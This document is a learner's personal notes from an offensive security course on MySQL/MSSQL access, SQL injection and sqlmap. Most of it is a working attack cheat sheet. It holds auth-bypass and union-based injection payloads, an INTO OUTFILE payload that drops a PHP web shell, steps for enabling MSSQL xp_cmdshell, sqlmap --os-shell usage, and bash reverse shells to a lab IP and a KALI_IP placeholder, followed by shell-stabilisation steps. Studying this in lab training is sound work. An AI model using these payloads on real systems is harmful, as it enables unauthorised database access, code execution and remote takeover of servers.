---
index: true
course: "thm"
chapter: "Offensive security"
concept: "Session 10"
---

# Session 10

the suffering is finally over 

MYSQL
- basic operations
	- select
		- informative
			- version()/@@version
			- system_user()
		- mysql
			- user
			- authentication string - user password stored and encrypted with [[Caching-SHA-256 algorithm]]
	- show
		- databases
- accessing sql system
	- `mysql -u <user> -p'<pass>' -h ip_addr -p 3306(default) --skip-ssl-verify-server-cert`
		- --skip-ssl-verify-server-cert - disable ssl encryption

Impacket (python framework for )

MSSQL (window native sql ecosystem)
- sys - sys admin, stores all internal system metadata and catalog
	- catalog - dbs of system information
		- sys.databases
		- sys.tables
		- sys.columns
		- sys.sql_logins
	- system views 
		- select name from master.sys.system_views;
- dbo - database owner, table specific metadata and database
	- databases - actual data
		- EXEC sp_tables @table_type = "'TABLE'"; - show tables
		- EXEC sp_help 'your_table_name';
- accessing sql system
	- `impacket-mssqlclient <name>:<pass>@ip_addr -windows-auth`
- show databases
	- select name form sys.databases
- running commands
	- EXECUTE sp_configure 'show advance options' , 1; - (enable adv opt)
	- RECONFIGURE - (comfirm and install)
	- EXECUTE sp_configure 'xp_cmdshell', 1; - ( enable command running)
	- RECONFIGURE - (comfirm and install)
### SQLi
- sql vuln are usually found using [[sqlmap]]
injection structure
- {condition} --(comment seperator) //(comment)
- standard
	- ' OR 1=1 -- // (auth bypass given username)
- error based 
	- ' OR 1=1 in (command) -- //
- union based
	- ' ORDER BY 1 -- // (column enum)
		- increment 1 slowly until errors 
		- thats x+1 number of columns
	- ' OR 1=1 UNION SELECT (field) from (table) -- //
		- note : the number of column has to be valid for union 
		- `' UNION SELECT 1,2,..,x-1, <command> -- //` 
			- `GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()`
				- table_schema = database() - user created database
				- group_concat(table_name) - csv output instead of rows
				- `LIKE %%` - enum
	- `' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //
`
			- common commands
				- database()
				- user()
				- version()
- Blind (boolean based)
	- time based 
```
offsec'                              ← closes the string, like before
AND IF(1=1, sleep(3), 'false')       ← the conditional probe
-- //                                ← comment out the rest
```
### code execution
- EXECUTE sp_configure 'show advance option', 1; (set show adv option to true)
- RECONFIGURE (install)
- EXECUTE sp_configure 'xp_cmdshell', 1; (enable shell)
- RECONFIGURE 
- code execution
	- EXECUTE xp_cmdshell 'command';
- UNION SELECT 'expression' INTO OUTFILE "path/to/dest" -- //
	- SELECT ' expression ' (echo resolved expression)
	- INTO OUTFILE (write to dir)
### automated attack
sqlmap
- sqlmap -u target/exe.php?cmd=1 -p cmd --dump
	- param (-p)
	- scan url (-u)
	- show entire database and credentials found (--dump)
- setting up shell
	- burpsuit intercept post request and save into file
	- run
		- sqlmap -r post.txt -p item --os-shell --web-root "/var/www/html/tmp"
### Exercise
```bash
bash -i >& /dev/tcp/192.168.45.234/4444 0>&1
```

note 
>if the injection site is redirected use the original? (no idea why)
>for mssql targets specify schema when its not under dbo
>burpsuite does not update with hosts

SQLmap
- `--froms` : check for forms and test them
- `--crawl=x` : check for injections points by crawling through web pages
- `--batch` : non interactive mode (just yes to everything)
-  `--banner or -b` : dbms banner ( reveals information )
- input
	- get
		- `-p` - specify param
	- post
		- use burpsuite to intercept
		- copy request
		- `-r` (request.txt) - specify request
	- misc
		- `--dbms` : set database type
			- MySQL
			- MMSQL
			- PostgreSQL
			- Oracle
			- SQLite
			- MariaDB
- output
	- `--dump` : extract data
	- `-D` : state database in comma sep format
	- `-T` : saa but table
	- `-C` : saa but column
- webshell
	- `--os-shell` - create shell
	- `--os-cmd` - execute command
	- `--web-root` - provide website root directory
>note
>generating linux shells
>os-shell> bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'
>python3 -c 'import pty; pty.spawn("/bin/bash")'
> export TERM=xterm
> ctrl z
> stty raw -echo; fg
> enter x2
